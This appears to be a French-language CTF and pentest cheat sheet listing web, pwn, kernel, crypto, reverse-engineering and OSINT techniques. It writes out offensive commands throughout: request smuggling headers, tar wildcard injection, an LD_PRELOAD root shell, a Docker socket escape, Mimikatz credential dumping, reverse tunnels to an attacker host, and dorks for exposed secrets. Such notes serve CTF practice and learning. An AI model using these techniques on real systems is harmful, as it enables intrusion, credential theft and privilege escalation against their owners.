- **PDF.js patché à moitié** : chaîner CVE-2018-5158 (service worker) et CVE-2024-4367, détourner `postMessage`, réinjecter `fontMatrix` via `/Domain`. Fusion de PoCs = remapper les IDs d'objets et le `xref` (`startxref`).
- **Smuggling TE/CL (K17 2026 duplex)** : `Transfer-Encoding: chunked` + `Content-Length: 0` sur la 1re requête, puis 2e requête après `0\r\n\r\n` ; si le proxy décide seul de la fin du chunk, attaquer la structure HTTP, pas les tokens filtrés. Remplacer TOUS les placeholders du write-up (une CL oubliée = 500).
- **CVE-2021-41773** : Apache 2.4.49 + CGI, `/cgi-bin/.%2e/.%2e/...` exécute le binaire au lieu de le lire ; si le flag est `exec` only, viser la RCE via cgi-handler.
- **`urljoin` + champ `account` contrôlé (macrohard azuer)** : injecter un schème absolu `account=file:///tmp/users/<user>/` pour remplacer l'API interne, puis concaténer la clé (`/permissions`, `/export`). Stager du JSON via les noms de fichiers multipart (`permissions`, `settings`, `.`) ; conserver le flag `elevated` en changeant de contexte. Un 500 peut être l'état attendu : forcer une exception non catchée (octet `\xff` → `UnicodeDecodeError`) pour que le cleanup soit sauté.
- **Parsers Go (DeadSec)** : clés dupliquées + casse ignorée + folding Unicode (`ſ`, `K`) → dernier gagne ; tag `json:"-,"` rend la clé littérale `-` active ; polyglottes JSON⊂YAML et XML tolérant le garbage → vérifier `DisallowUnknownFields`.
- **Derniers réflexes web** : `/admin` → 401 n'est pas une fin (Next.js CVE-2025-29927, `x-middleware-subrequest: src/middleware:` ×5). Si `String.fromCharCode` filtre 65..122, ajouter `0x10000` à chaque code (Unicode truncation). Exfil sans réseau : `throw new Error(fs.readFileSync(...))` renvoie le contenu dans le message d'erreur client.

## Web : path traversal → RCE via IPC interne

- **Chercher les fautes de frappe dans les sanitiseurs** : une fonction de sanitisation de nom de fichier peut avoir une variable mal nommée (ex. `filneame` au lieu de `filename`) qui fait que le nettoyage ne s'applique jamais à la valeur réellement retournée/utilisée — toujours lire le code (ou tester en aveugle `../../../etc/passwd`) avant de supposer qu'un filtre est actif.
- **`str.replace(x, y, 1)` sur un chemin == remplace la PREMIÈRE occurrence, pas forcément celle voulue** : si une extension/format est injectée dans le chemin cible via `replace`, placer un fragment identique PLUS TÔT dans le chemin détourne le remplacement vers un autre endroit du path — exploitable pour faire atterrir une chaîne contrôlée n'importe où dans le chemin final.
- **Extension calculée sur le DERNIER `.`** (`rsplit('.', 1)`) : si le chemin cible contient lui-même des points, l'extension détectée peut ne pas être celle qu'on croit — exploiter cette confusion pour glisser un chemin absolu derrière un nom de fichier apparemment anodin.
- **Cibler les file descriptors internes via `/proc/<pid>/fd/`** quand le filesystem est read-only partout sauf `/tmp`/`/proc` : un process qui utilise un `multiprocessing.Pool` ou tout IPC par pipes a ses fds listés et potentiellement écrivables depuis `/proc/self/fd/N` (ou `/proc/<pid>/fd/N`) — écrire dans ce pipe peut injecter des données dans le protocole IPC interne du parent (ex. `pickle` désérialisé côté parent = RCE direct).
- **Encoder un payload binaire dans les pixels d'une image** pour contourner un format de sortie contraint (ex. sortie forcée en image par une lib comme Pillow) : choisir un format d'image dont l'en-tête contient un nombre d'octets "à ignorer" suffisant pour placer le vrai payload après, et encoder chaque octet utile dans un canal de couleur (ex. canal bleu d'un pixel `#FFFFxx`) d'une image dimensionnée pour contenir tout le payload.

## Misc / Jails Python : modules à effet de bord à l'import

- **Modules stdlib exécutables à l'import** : certains modules de la stdlib Python exécutent du code dès l'import si leur bloc `if __name__ == '__main__':` est absent ou mal placé (ex. `venv.__main__`). Dans un jail limité à `__import__`/`setattr`/`getattr`, chercher spécifiquement les sous-modules `__main__` ou modules avec code au niveau top-level qui dépend d'attributs globaux modifiables (`sys.argv`, `sys._base_executable`...).
- **Détourner l'exécution via des attributs globaux avant l'import** : si le jail permet `setattr(module, attr, value)` en boucle avant d'importer un module cible, détourner des attributs comme `sys.argv` ou `sys._base_executable` pour rediriger ce que le module exécutera réellement une fois importé (ex. pointer l'exécutable attendu vers `pdb.py` pour obtenir un interpréteur interactif).
- **Injection de code via génération dynamique avec caractères de contrôle** : des modules comme `dataclasses` génèrent du code Python à partir de chaînes internes (`_FIELDS`, noms de méthodes) — si ces chaînes sont modifiables et que le générateur ne les échappe pas, injecter des `\r`/tabulations peut casser l'indentation du code généré pour y insérer des instructions arbitraires (ex. `breakpoint()`), déclenché simplement en import ult à nouveau un module qui force la (re)génération (ex. `pstats`).
- Toujours vérifier si la solution nécessite un droit d'écriture dans le cwd (certaines méthodes échouent sans) ; chercher des alternatives sans écriture disque si le cwd est read-only.

## Pwn x86-64 : alignement de pile avant `system()`/libc SSE

- **Overflow qui atteint `win()` mais `system()` reste muet** : sur un binaire x86-64 avec NX désactivé, écraser directement l'adresse de retour par l'adresse de la fonction gagnante (ex. `b'A'*offset + p64(win)`) peut effectivement y sauter (message visible) sans que l'appel interne à `system()`/libc produise de sortie. Cause : l'ABI x86-64 exige un alignement de pile sur 16 octets juste avant un `call`, et sauter par simple `ret` (sans passer par un vrai `call`) laisse la pile désalignée de 8 octets — ce qui casse les instructions SSE (`movaps`) utilisées en interne par libc. Fix : insérer un gadget `ret` simple (souvent trouvable en fin de `main`, un `c3` isolé) entre le padding et l'adresse de la fonction cible, pour absorber les 8 octets manquants et réaligner la pile avant l'appel réel.

## Pwn : format string avec troncature par octet nul

- **Format string où l'on doit injecter un spécificateur positionnel (`%N$s`) ET une adresse brute contenant des octets nuls dans le même buffer** : toujours placer le spécificateur de format en PREMIER puis l'adresse en second — jamais l'inverse. Si l'adresse (little-endian, souvent avec des `\x00`) est placée avant le format, la chaîne C passée à `printf` est tronquée au premier octet nul rencontré et le format n'est jamais atteint, donnant un `printf` muet sans erreur explicite. Méthode pour trouver l'offset de l'argument positionnel correspondant à l'entrée utilisateur : envoyer un buffer connu suivi de `%1$p.%2$p...%N$p` et repérer où apparaît la valeur hex correspondant exactement au buffer injecté ; valider avec deux blocs de 8 octets distincts pour confirmer le mapping linéaire octets→argument.

## OSINT : en-têtes email usurpés + indices visuels sur photo jointe

- **Scénario BEC/arnaque au président** : le `From:` affiché est systématiquement usurpé. Toujours extraire et comparer `Return-Path`, `Sender` et `Authentication-Results` (`dkim`/`spf`/`dmarc`) — l'identité réelle de l'expéditeur (adresse Gmail/Yahoo générique) s'y trouve même quand le `From:` imite un domaine officiel, et un échec simultané des 3 vérifications confirme le spoofing.
- **Photo jointe comme preuve/justificatif** : les éléments apparemment décoratifs d'une photo (logo sur un objet au premier plan — gobelet, sac, étiquette — et panneau de rue/enseigne flouté en arrière-plan) sont souvent les vrais indices de corrélation d'identité et de géolocalisation dans un challenge OSINT. Vérifier systématiquement si un détail visuel (nom de marque/établissement) recoupe une donnée textuelle déjà en main (ex. le pseudo d'une adresse email).

## Pwn avancé (ROP via PTY / kernel backdoor / call gates)

- **ROP/shellcode envoyé via un PTY (`socat`)** : un pseudo-terminal avec `IEXTEN` actif mangle/intercepte les octets non imprimables (ex. ceux qui matchent des caractères de contrôle du driver tty). Échapper CHAQUE octet à risque avec le caractère `VLNEXT` (généralement `Ctrl-V`, `\x16`) avant de l'envoyer, puis terminer par `VEOF` (`Ctrl-D`, `\x04`) pour forcer le flush du buffer du PTY et que le process cible voie enfin toutes les données envoyées. Sans ça, un payload binaire envoyé via un PTY peut arriver tronqué ou corrompu sans erreur apparente.
- **Chaîne ROP trop courte pour le payload complet** : si l'espace disponible pour la première chaîne ROP est insuffisant, chercher un gadget de pivot de stack vers une zone à adresse plus basse (buffer précédent encore en mémoire) pour "rallonger" l'espace disponible en 2 temps ; si toujours insuffisant, mixer des fragments de shellcode directement dans la chaîne de pivot en réutilisant les registres déjà positionnés par les gadgets précédents (ne pas les réinitialiser inutilement).
- **Écrire le shellcode en C plutôt qu'en assembleur** quand la taille/complexité le permet : un Makefile + linker script dédié (`.lds`) compile un shellcode position-indépendant propre, bien plus rapide à itérer que de l'assembleur à la main.
- **Shellcode loader en deux étages si la lecture réseau est peu fiable** : un unique `read()` peut ne récupérer qu'une partie du payload sur un réseau instable. Construire un tout petit loader initial qui boucle sur `read()` jusqu'à obtenir la taille attendue, puis charge les étages suivants (construits en ordre inverse pour connaître leur taille à l'avance).
- **Kernel backdoor via LDT call gate (`modify_ldt`)** : si un module kernel backdoor expose la création d'un "call gate" dans la LDT, on peut créer un descripteur LDT "normal" (pas un vrai call gate — `modify_ldt` userspace ne permet que ça) à un index précis, puis déclencher le module pour qu'il le transforme en call gate exécutable avec le bon sélecteur/DPL. Un call gate LDT accessible depuis l'espace utilisateur donne une primitive de saut direct en ring 0 — c'est explicitement pourquoi AMD64 a gardé les call gates comme vecteur d'attaque connu (cf. commit kernel PTI de 2017).
- **Stabiliser une exécution kernel "en limbo" après un saut direct type call gate** : désactiver les interruptions immédiatement (sinon un handler d'interruption non préparé à cet état provoque un stack overflow) ; localiser la base du kernel via `MSR_LSTAR` (adresse de `entry_SYSCALL_64`) ; désactiver SMAP (`%cr4`) pour pouvoir lire/écrire ; copier son propre shellcode vers une page kernel accessible en écriture (désactiver write-protect via `%cr0`), puis basculer `%cr3` vers les tables de pages kernel ; utiliser `swapgs` pour accéder aux variables per-CPU.
- **Privesc kernel minimaliste une fois en ring 0** : patcher `__secure_computing()` pour retourner 0 immédiatement désactive seccomp (plus propre : clear le flag `SYSCALL_WORK_SECCOMP`) ; pour devenir root, mettre TOUS les champs uid/gid de `current->cred` à 0 plutôt que de remplacer le pointeur `cred` entier par `init_cred` (qui casse le refcounting et crash le kernel).
- **Retour propre vers l'espace utilisateur** : restaurer tous les registres de contrôle modifiés (`%gs`, `%cr0`, `%cr3`, `%cr4`, segments `%ds`/`%es`), et utiliser `iretq` pour réactiver le flag d'interruption de façon atomique avec le retour (éviter un retour classique + `sti` séparé qui laisse une fenêtre où une interruption en attente plante tout).
- **Ne jamais présumer qu'un objectif annoncé ("full root shell") signifie que le flag est immédiatement visible** : explorer récursivement même après une escalade complète réussie — certains challenges planquent le flag plusieurs niveaux de dossiers cachés plus loin (`.dossier_cache/.encore_plus_cache/.genflag`) à titre de troll volontaire.

## Boîte à outils privesc Linux (GTFOBins/capabilities/cron/kernel)

- **Checklist rapide** : `sudo -l` (GTFOBins) ; `find / -perm -4000 -type f 2>/dev/null` (SUID, GTFOBins) ; `getcap -r / 2>/dev/null` (capabilities, ex. `cap_setuid` sur python3 → `os.setuid(0)`) ; `/etc/passwd` writable → ajouter un user root ; clés SSH (`find / -name id_rsa 2>/dev/null`).
- **Cron wildcard injection** : si un cron exécute `tar czf backup.tar.gz *` dans un dossier où on peut écrire, créer des fichiers nommés `--checkpoint=1` et `--checkpoint-action=exec=sh shell.sh` — `tar` les interprète comme des options et exécute `shell.sh`. Toujours surveiller les cron avec `pspy64` plutôt que deviner.
- **LD_PRELOAD/LD_LIBRARY_PATH en sudo** : si `sudo -l` montre `env_keep+=LD_PRELOAD`, compiler un `.so` avec `_init()` qui fait `setuid(0); system("/bin/bash -p")`, puis `sudo LD_PRELOAD=/tmp/pe.so <commande_autorisée>`.
- **Docker escape** : vérifier `/.dockerenv` + `cat /proc/1/cgroup | grep docker` ; si le socket Docker est monté, `docker run -v /:/mnt --rm -it alpine chroot /mnt sh` donne root sur l'hôte directement.
- **NFS `no_root_squash`** : `showmount -e <ip>`, monter le partage, copier un `bash` depuis l'attaquant avec le bit SUID posé AVANT de l'écrire sur le partage (le squash ne s'applique qu'à l'écriture distante, pas au bit déjà présent).
- **Kernel exploits connus à tester par version** : DirtyPipe (CVE-2022-0847, Linux 5.8+), PwnKit (CVE-2021-4034, polkit pkexec), Baron Samedit (CVE-2021-3156, sudo <1.9.5p2), DirtyCow (CVE-2016-5195, Linux 2.6.22-4.8.3) — vérifier `uname -r` avant de chercher plus loin.

## Boîte à outils privesc Windows (tokens/services/registre)

- **`whoami /priv` en premier réflexe** : `SeImpersonatePrivilege`/`SeAssignPrimaryTokenPrivilege` → attaques "Potato" (PrintSpoofer, GodPotato, JuicyPotatoNG selon version Windows) pour obtenir un shell SYSTEM depuis un service compte. `SeBackupPrivilege` → copier SAM/SYSTEM (`reg save`) même sans droits de lecture normaux. `SeTakeOwnershipPrivilege` → prendre possession de n'importe quel objet.
- **Services mal configurés** : `wmic service get name,pathname` pour repérer un chemin non quoté avec espaces (unquoted service path) ; `accesschk.exe -uwcqv "Everyone" *` pour les permissions faibles sur binaire de service, modifiable directement via `sc config <service> binpath= "..."` puis `sc stop`/`sc start`.
- **AlwaysInstallElevated** : si les deux clés registre (HKLM et HKCU) valent 1, un `.msi` généré par `msfvenom` s'installe avec élévation automatique.
- **Credential harvesting post-accès** : Mimikatz `sekurlsa::logonpasswords` (LSASS), `lsadump::sam`/`lsadump::secrets`, DPAPI pour déchiffrer les mots de passe Chrome stockés. WinPEAS/PowerUp/Seatbelt/SharpUp comme réflexes d'énumération automatique avant de chercher à la main.

## Pivoting / tunneling

- **SSH tunnels** : `-L` (forward local), `-R` (forward distant, exposer un listener local à la cible), `-D` (SOCKS dynamique, à utiliser avec `proxychains`). Double pivot = chaîner deux `-L` via `-p <port du premier tunnel>`.
- **Chisel** : `chisel server -p 8080 --reverse` côté attaquant, `chisel client <ip>:8080 R:socks` côté cible pour un SOCKS5 complet sans SSH.
- **Ligolo-ng** : crée une interface tun locale (`ip tuntap add ... mode tun`), agent côté cible, puis `ip route add <réseau interne> dev ligolo` pour un accès DIRECT au réseau interne (pas besoin de proxychains).
- **Proxychains** : toujours tester avec `-q` et `-T4 --top-ports 100` pour limiter la lenteur du scan à travers un tunnel SOCKS.

## Pentest chaîné (chroot / privesc / pivot)

- **Chroot jailbreak classique** (si capability `CAP_SYS_CHROOT` disponible) : créer un sous-dossier (`mkdir foo`), `chroot` dedans (la racine apparente devient `.../foo`), puis `cd ..` plusieurs fois pour remonter au-delà de l'ancienne racine réelle jusqu'à `/` du système hôte, et `chroot .` une dernière fois pour fixer la vraie racine comme nouvelle racine. Fonctionne dès qu'un process privilégié (racine effective ou capability chroot) permet d'appeler `chroot()` arbitrairement.
- **Redis exposé + PHP sur la même machine → RCE `www-data`** : technique classique "Redis webshell PHP" (écrire une entrée Redis qui finit comme fichier `.php` dans le webroot si `dir`/`dbfilename` sont contrôlables, ou via `MODULE LOAD` si modules autorisés). Toujours scanner les ports internes (6379 redis, 80/443 web) depuis un point d'accès limité avant de conclure à une impasse — la PE vient souvent d'un service interne non accessible depuis l'extérieur.
- **GTFOBins à vérifier systématiquement sur tout sudoers inhabituel** : des commandes a priori inoffensives autorisées en `sudo` (`cowsay`, `cowthink`, et bien d'autres listées sur gtfobins.github.io) peuvent exécuter du contenu arbitraire via leurs options de "customisation" (`cowsay -f /tmp/script.sh x` exécute `script.sh` et affiche sa sortie, sans drop de privilèges). Dès qu'un `/etc/sudoers.d/*` liste un binaire inattendu, chercher son entrée GTFOBins avant d'abandonner.
- **`linpeas.sh` en premier réflexe de privesc Linux** : lance une énumération complète (sudoers, capabilities, SUID, cron, services) qui repère ces patterns automatiquement plutôt que de chercher à la main.

## Services exotiques / RCE via fonctionnalités légitimes

- **Langage server (LSP) exposé en socket brut** : cadrage JSON-RPC `Content-Length: <len>\r\n\r\n{...}` (pwntools `io.send(...)`). Activer `xml.trace.server` pour dumper `initialize`/`didOpen`/`hover` et reproduire le protocole. XXE possible via une fonctionnalité "hover"/preview qui résout des URLs externes (`xsi:schemaLocation` → XSD hostile avec entité `file://` dans `xs:documentation`) — même sans retour direct, observer les logs ou le comportement pour confirmer la lecture de fichier. Chercher une option de LOGGING dans la doc officielle du service (`xml.logs.file`) : rediriger le fichier de log vers un chemin exécutable (ex. `run.sh` +x) avec `%0a` dans l'URL de téléchargement injecte une ligne exécutée à la fermeture (`method: "exit"`).
- **RCE via écriture dans un script shell en cours d'exécution** : un script shell est interprété LIGNE PAR LIGNE à l'exécution — si on peut faire planter/sortir le process actuel (ex. forcer une erreur ou un timeout) puis écrire de nouvelles lignes APRÈS la position de lecture actuelle dans le même fichier shell en cours d'exécution, ces lignes seront exécutées à la reprise, sans nouvelle connexion.

## Crypto avancé (secret sharing / factorisation)

- **Shamir Secret Sharing avec peu de shares et PGCD/LCM connus** : si les `x_i` des parts sont petits (ex. 16 bits) et qu'on a peu de shares par rapport au degré du polynôme, mais que le LCM des `x_i` dépasse la taille du coefficient recherché, on peut retrouver EXACTEMENT chaque coefficient `a_k` par CRT successif : `a_0 mod x_i` via `y_i mod x_i`, puis soustraire `a_0` et diviser par `x_i` pour isoler `a_1`, et répéter couche par couche.
- **Factorisation par recherche binaire sur fonction strictement croissante** : si un nombre composite est construit comme `n = g(p)` avec `g` strictement croissante en `p` (ex. `p * f(p)` où `f` transforme les chiffres de `p`), une simple recherche binaire sur `p` (test `g(p) < n ?`) suffit à factoriser `n` sans algorithme de factorisation classique — chercher ce genre de construction dès qu'un challenge crypto définit une fonction de génération de nombre "originale"/"custom".
- **Prune-and-search modulo une petite base** : si deux inconnues `a`, `b` dans un produit `a*b=n` sont connues chiffre par chiffre dans une certaine base (10, 256...), on peut déterminer chaque chiffre de poids faible en résolvant `n mod base^k` progressivement (recherche exhaustive sur les quelques chiffres restants à chaque étape), remontant la valeur complète sans force brute globale.
- **Courbe elliptique sur `Z/n²` avec a,b inconnus (HITCON 2022 Chimera)** : éliminer a,b sur 3 points, prendre le `gcd` des candidats → `n²` puis `sqrt`. Avec `gift = #E(Fp)·#E(Fq)`, multiplier un point jusqu'au `ZeroDivisionError` puis `gcd(v,n)` donne p. Coordonnées `< 2^256 ≪ n²` → LLL avec matrice de mise à l'échelle. ECDLP modulo p² via homomorphisme (mult. par l'ordre puis `x/y`) + CRT. Hidden subset sum → Nguyen-Stern (2 LLL + combinaisons aléatoires).
- **WebCrypto forgé** : generators premiers lisses → Pohlig-Hellman + CRT pour forger `(n,e,d)` ; Chromium/BoringSSL refuse `e ≥ 33 bits`, tester Firefox.
- **Fuite partielle d'exposant CRT / d (K17 2026, ePrint 2004/147 = Campagna–Sethi)** : avec `leak`, `N`, `e`, `c`, balayer petits `a,b` dans `[1,e)`, poser `M = e*leak - 2 + a + b`, résoudre `M² - 4abN` ; si le discriminant est un carré parfait, `q = (M + sqrt)//(2b)` et vérifier `N % q == 0` → `d = e⁻¹ mod φ`, déchiffrer.
- **Oracles et homomorphie** : padding CBC → forger l'IV octet par octet en distinguant valide/invalide ; Paillier, `x||\x00` = ×256 sans mod → oracle de débordement mod n + recherche binaire ; oracle RSA refusant `i >= n` → binary search ~1024 requêtes ; homomorphie + AES-ECB 512 bits → multiplier `ct` par `m^e`, comparer blocs de 16 octets, 4 essais par requête.
- **Exposant « durci » et signatures** : `d = k^r mod φ` → solution de Pell, `r` petit → attaque de Wiener par fractions continues de `e/n`. Signature `c == s^(e²)` → forger `(A, 1, 1)` avec `A = r*s^e mod n`. Sous-groupe d'ordre q → choisir `m0=0,m1=1` et tester `pow(c-m, q, p) == 1`.
- **Courbes et signes (DeadSec)** : points `(x, y²)` avec p inconnu → élimination linéaire, `gcd` des multiples → p puis a,b ; ordre lisse → Pohlig-Hellman/BSGS ; 2 polynômes en `qhi/qlo` → Groebner/resultant + CRT ; `p ≡ 5 mod 8` → `pow(x,(p+3)//8,p)` ; 2^50 choix de signes → MITM 25/25 sur les sommes mod o ; état connu mod p seulement → HNP/LLL pondéré sur `s_i = y_i + l_i*p`.
- **Divers** : saut de LCG de 10^18 états via la forme close `a^k*s + b*(a^k-1)/(a-1)` ; bits bas de φ divulgués → BFS bit à bit sur `p,q mod 2^i` puis Coppersmith ; ECDSA avec nonce = secret + account_id et 2 signatures → `d = A + B·Δ`, Δ < 2^64 → kangaroo ; circuit Plonk sans borne sur `k0,k1` → extgcd(P, 2^60) ; Feistel custom → plaintext nul donne le keystream, invariant `a1^a2^a3`.

## OSINT / Social

- **Plateforme d'intel fournie par le CTF** (recherche par hash/mot-clé/alias) : centraliser tous les IOC collectés (hash fichier, magic bytes, seed/clé en clair dans un binaire, noms de groupes/opérations) puis chercher CHAQUE IOC individuellement sur la plateforme — un seul peut remonter la bonne fiche.
- **Phishing SMTP interne / webmail vs IMAP** : un service IMAP tarpité (fail2ban) peut rejeter des credentials valides alors que le webmail (Roundcube etc.) les accepte sans problème — toujours tester les deux surfaces avec les mêmes creds.
- **Géolocalisation depuis une photo (OSINT)** : utiliser un modèle IA pour identifier le landmark/bâtiment visible, puis VÉRIFIER soi-même la position exacte sur carte plutôt que de faire confiance au premier résultat — sur une photo ne montrant qu'une face d'un bâtiment, la vue satellite/street-view à l'adresse suggérée peut ne pas correspondre (angle différent) : regarder tous les détails visibles (façade, enseignes, position du soleil/ombres) avant de valider. Si le flag attend un Plus Code (`openlocationcode`), et qu'on a une estimation approximative, bruteforcer les variantes de suffixe du Plus Code autour de l'estimation plutôt que de chercher la précision parfaite du premier coup.
- **Credentials trouvés par OSINT simple** peuvent suffire sans aller jusqu'à la technique complexe proposée par l'énoncé (ex. capture NTLMv2 via UNC) — tenter le chemin direct avant la voie longue.

## Reverse / Rust

- **Rust « premier projet » (HITCON 2023 the-blade)** : inverser le pipeline Python du checker avant le binaire. Chaîne typique sur blocs 32-bit : XOR → `~` → rotate `((v>>21)|(v<<11)) & 0xffffffff` → soustractions de magic. Permutation inverse + inverse modulaire `pow(b, -1, 257) - 1`, répété 256×.
- **Packeurs et plateformes exotiques** : PyInstaller → `pyinstxtractor.py` + pylingual sur le `.pyc` ; Nuitka onefile → exécuter pour dumper dans `%TEMP%`, helper + xref chaîne `__main__`, patcher la condition booléenne en `if(1)` ; Unity/Il2Cpp → `Il2CppDumper.exe GameAssembly.dll global-metadata.dat Dump/`, lire `m_LocalPosition` (UABEA) et reconstruire `sha256(prev+x+y+z)`.
- **Observer avant de déscompiler** : binaire Rust avec debug_info → lire les appels `alloc::string::*` comme des déclarations ; `Iterator::map<>` sans callback visible → tester en dynamique (`x/16gx $sp`) ; sortie `.bin` de 0/1 → BP avant/après et comparer `$rdi` au pointeur de retour ; erreur « another process is running » → patcher `op()` / `sub rsp,8` en `ret`.
- **Patterns de check** : suite d'entiers en boucle = Fibonacci → table ASCII→Fn + greedy sur bitstring ; `len<=3` vs code plus long → inverser `jle` en `jg` (`0x7e`→`0x7f`) ; BP sur le `cmp` de longueur pour lire `s2` de `memcmp` ; XOR de 2 tableaux constants → `bytes(x^y ...)` ; CRC32 cible → `zlib.crc32(xor(in[:4],in[4:8]))` ; RC4 supposé → watchpoint `rwatch *addr` et comparer 3 entrées ; 9 octets / ops 32-bit → z3 `BitVec(32)` sur `string.printable` (recherche bornée, pas 1885 bits).
- **VM / JIT / eBPF** : binaire qui spin → parser le tableau d'instructions (stride fixe dans `.rodata`) ; ops réversibles `add/sub/xor` et xor-swap → inverser depuis l'état gagnant puis self-check ; opcodes UUID → tracer `(rcx,rdi,rsi)` et convertir en équations ; LLVM/JIT → BP sur le call JIT, `dump binary memory` la page r-x ; eBPF/XDP `.o` → `llvm-objdump -S --no-show-raw-insn prog.o` ; WASM avec clé dans le segment data → `wasm2c` / `wasm-decompile`.
- **Animation / frames (K17 2026)** : frames consécutives = couples clair/chiffré → reconstruire la table de règles en comparant `i,i+1` ; ignorer les tuples `(0,0,0)` de padding ; décalage d'une frame sur le split → `step=i+1` ; permutation 0..255 → inverser factoradic/Lehmer via `math.factorial`.

## Pwn : primitives courtes et PRNG

- **FSB → GOT overwrite par mots de 2 octets (huge binary)** : leak libc via `%32$p`, calculer `system`, décomposer l'adresse cible en 3 mots 16-bit, trier les écritures par VALEUR croissante, émettre `%1$<delta>c` puis `%<arg>$hn` avec `count = value` (jamais `+=`). Padding à 64 octets pour aligner les adresses ajoutées à la fin ; le 2e input `/bin/sh` déclenche `system`.
- **Écriture arbitraire 1 octet** : viser l'octet de poids faible du pointeur lui-même (borne souvent `addr <= &var`) ; un pointeur de balance redirigé vers `rbp+8` transforme une soustraction en write sur saved RIP. Relire l'adresse à chaque connexion à cause de l'ASLR ; si le dernier octet retombe à `0x00`, retenter.
- **Index signé / `win == numbers[-1]`** : si `win` est déclaré avant `int numbers[7]`, un index négatif l'atteint. Conditions bizarres (`i != 7`, `accum == 67` qui fait un `i++` en plus) = sauter la borne ; écrire `i` lui-même dans la zone writable pour inverser le sens du parcours (`numbers[10] = -2`, puis `i++` → `-1`). Après corruption, renvoyer des valeurs sûres (`1` ×7) pour sortir proprement.
- **Stack printer fourni (`ptrace` + `int3`, `SNAPSHOT()`)** : lire le layout au lieu de le deviner (2 ints par slot de 8 octets). Même réflexe pour `srand(time(NULL))` : réimplémenter glibc TYPE_3 (ADD 31, f=3, r=0, output `>>1`) en Python et valider contre un petit programme C, puis scanner les secondes futures où `rand()%36 == 0` et se connecter au bon instant. Pari gagnant maximal sans overflow : `W = 999999990` → `10 - W + 2*W = 1000000000`.
- **Mélange `scanf`/`fgets`** : un `flush()` consomme une ligne avant le `fgets` suivant → toujours envoyer deux lignes à la fin (`a\nb\n`).
- **House of Spirit sur la stack (make a wish)** : index négatif sur un tableau de pointeurs + nom/prénom scindés sur `0x20` → forger un header de chunk (`0x90` → `0xa1`, `PREV_INUSE`) dans le buffer stack, `free()` le pointeur stack, puis `malloc` rend cette adresse. Retourner vers `_start` plutôt que `main` au 2e passage ; ajouter un gadget `ret` avant `system` pour l'alignement glibc moderne. `system("clear")` au démarrage : patcher 5 octets en NOP.
- **Environnement d'exécution** : extraire libc/ld exacts du Dockerfile (`docker cp -L` suit les liens) puis `patchelf --set-interpreter ./ld.so.2 --set-rpath '$ORIGIN'`. Sur une plateforme gVisor, le comportement diffère du docker local (overlayfs, ASLR) : ne pas conclure trop vite à un bug d'exploit.

## V8 / WASM

- **Liftoff i64 index (deadv8)** : un patch d'une ligne commente `clear_i32_upper_half` → index i64 non tronqué = OOB sur un array WASM. Reproduire le test amont `liftoff-wasmarray-i64-indexing.js` avec `--sandbox-testing` et l'API memory corruption (`Sandbox.getAddressOf`, `Sandbox.getObjectAt`, `Sandbox.MemoryView`) ; extraire le bytecode du builder via `toBuffer()`, compiler le `.wat` avec le compilateur GC.
- **Corruption de type funcref** : via une `WebAssembly.Global anyfunc`, récupérer `WASM_FUNC_REF_TYPE` → Map → typeinfo puis écrire `typeinfo_sub.supertypes[0] = map_sup` pour faire accepter `fn_l_l` comme `fn_i_l` par `call_indirect`. Ensuite `u8arr_set(arr, 0x424200012345n, val)` : l'index 64-bit est tronqué en 32-bit → écriture hors bornes.
- **Tester le handler de crash avant d'écrire l'exploit complet** : si le harness affiche un fichier lors d'une violation sandbox, un simple `import()` suffit parfois (solution non intentionnelle).

## Pwn : QEMU / noyau / FSB (compléments)

- **QEMU PCI MMIO (HITCON 2023 wall-maria)** : `mmio_write` contrôle `src`/`off` → OOB sur `buff`. Contiguïté virtuelle ≠ physique → hugepages (`vm.nr_hugepages=32`, mmap `MAP_SHARED|MAP_ANONYMOUS|MAP_NONBLOCK`) et GVA→GPA via `/proc/self/pagemap`. Leak de pointeurs → fake `mmio.ops` (write = `mprotect@plt`, read = shellcode ORW position-indépendant). « library-agnostic » = dériver la base de QEMU d'un leak, jamais d'offsets figés.
- **Double free LKM → Dirty Pipe (HITCON 2023 wall-rose)** : `open` sans mutex sur un pointeur global + `release` → double free ; transformer en RW via `msg_msg` (`chunk+0x48`, tailles 0x31..0x400), lire les leaks (`vmemmap`, `page_cache_pipe_buf_ops`). Dirty Pipe : `splice` puis forger `PIPE_BUF_FLAG_CAN_MERGE=0x10` dans `pipe_buffer` → écrire dans un fichier read-only ; restaurer le fichier cible après privesc.
- **FSB one-shot (HITCON 2023 wall-sina)** : viser `_dl_fini` et le linkmap resté sur la pile ; écrire `8` dans un byte du linkmap décale `l_addr` → `FINI_ARRAY` rappelle `main` (boucle). Sorties hors pile via `fork` + 2 pipes, arb_write `%hhn` octet par octet, `usleep(10000)` pour synchroniser.
- **Stages envoyés d'un coup + SIGTERM** : derrière un socat qui tue la session en ~0.4s, `sigfillset` + `rt_sigprocmask(SIG_SETMASK)` puis `dup2(0,1/2)` et `execve` ; listener local puis envoi de `STAGE0+STAGE1+STAGE2` en une seule fois.

## OSINT / Social (compléments)

- Corrélation multi-plateformes : `sherlock`, `namechk`, Maltego ; graphe de followers via Gephi/NodeXL. Metadata `exiftool` + reverse image (Bellingcat). Dorking : `site:`, `inurl:`, `filetype:env intext:DB_PASSWORD`, `intitle:"index of" ".env"`. Lien raccourci → page relais qui logge IP/UA/referer (`HTTP_X_FORWARDED_FOR`). Phishing ClickFix = « Verify you are human » + Win+R/Ctrl+V → empoisonnement du presse-papiers. Callback derrière NAT : `ssh -R 80:localhost:8000 localhost.run`. Le dépôt Hacking-Social_Media-Accounts est théorique : référentiel d'idées, pas d'exploits validés ; hors périmètre CTF sans autorisation.

## Catalogue HTB : signal → technique (checklist de couverture)

Source : index `challenges/` de momenbasel (challenge → difficulté → « Key Techniques »). Techniques absentes des sections précédentes ; ne pas télécharger les write-ups liés tant que la couverture locale suffit.

- **Web** : NoSQL/MongoDB opérateurs (`$ne`, `$regex`) — login/recherche JSON ; extraire champ par regex.
- **Web** : XPath injection — input réinjecté dans une requête XML ; tester `' or '1'='1`.
- **Web** : Cypher/Neo4j injection — app graphe/Neo4j ; injecter dans clauses `MATCH`/`WHERE`.
- **Web** : GraphQL — endpoint `/graphql` ; introspecter le schéma, chercher champs/IDOR cachés.
- **Web** : gRPC/Protobuf exposé — service binaire/web-grpc ; introspecter `.proto`/reflection, rejouer requêtes.
- **Web** : Cache poisoning / désync cache — CDN/proxy/cache ; varier headers et clé de cache pour servir contenu empoisonné.
- **Web** : Nginx alias/LFI misconfig — chemins statiques/alias ; tester `..%2f` et off-by-slash hors root.
- **Web** : Tar slip — upload `.tar` traité serveur ; entrée `../` écrivant hors répertoire cible.
